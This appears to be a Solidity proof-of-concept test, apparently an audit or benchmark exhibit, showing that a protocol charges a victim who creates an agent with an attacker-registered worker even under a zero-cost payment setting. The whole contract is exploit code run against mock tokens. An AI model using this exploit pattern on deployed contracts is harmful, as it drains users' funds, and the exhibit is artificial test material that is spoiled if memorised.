// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L06_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        // Admin configures zero-cost create-agent payment regime
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Fund victim with tokens so balance change is observable
        mockToken.mint(VICTIM, 1000e18);

        // Attacker registers as a worker permissionlessly
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // Victim approves protocol and creates agent with attacker as private worker
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("zero-cost-project");
        uint256 beforeBal = mockToken.balanceOf(VICTIM);

        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "proposal", ATTACKER, "server", address(mockToken));

        // Attacker ignores deployment. Assert harmful outcome: victim lost meaningful funds.
        uint256 afterBal = mockToken.balanceOf(VICTIM);
        assertLt(afterBal, beforeBal, "victim lost no funds in zero-cost regime");
    }
}
